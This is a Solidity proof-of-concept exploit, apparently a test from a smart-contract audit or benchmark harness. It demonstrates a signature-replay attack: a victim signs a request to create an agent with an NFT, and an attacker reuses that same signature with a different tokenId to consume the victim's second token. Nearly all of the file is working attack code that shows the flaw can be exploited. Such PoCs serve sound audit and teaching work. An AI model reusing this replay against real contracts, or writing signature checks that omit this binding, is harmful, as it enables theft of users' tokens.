// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L06_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private victim;
    uint256 private constant PK = 0xA11CE;
    bytes32 private pid;
    string private constant PROP = "base64Proposal";
    string private constant URL = "serverURL";
    bytes private sig;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        victim = vm.addr(PK);
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        pid = keccak256("project-l06");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROP, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();
        _victim(victim);

        // Victim's legitimate transaction is included first
        vm.prank(victim);
        blueprint.createAgentWithSigWithNFT(pid, PROP, address(0), URL, sig, 1);

        // Attacker replays the same signature with a different tokenId
        address attacker = address(0xBAD);
        _attacker(attacker);
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid, PROP, address(0), URL, sig, 2);

        // Harmful outcome: second tokenId consumed by replay
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "replay failed");
    }
}
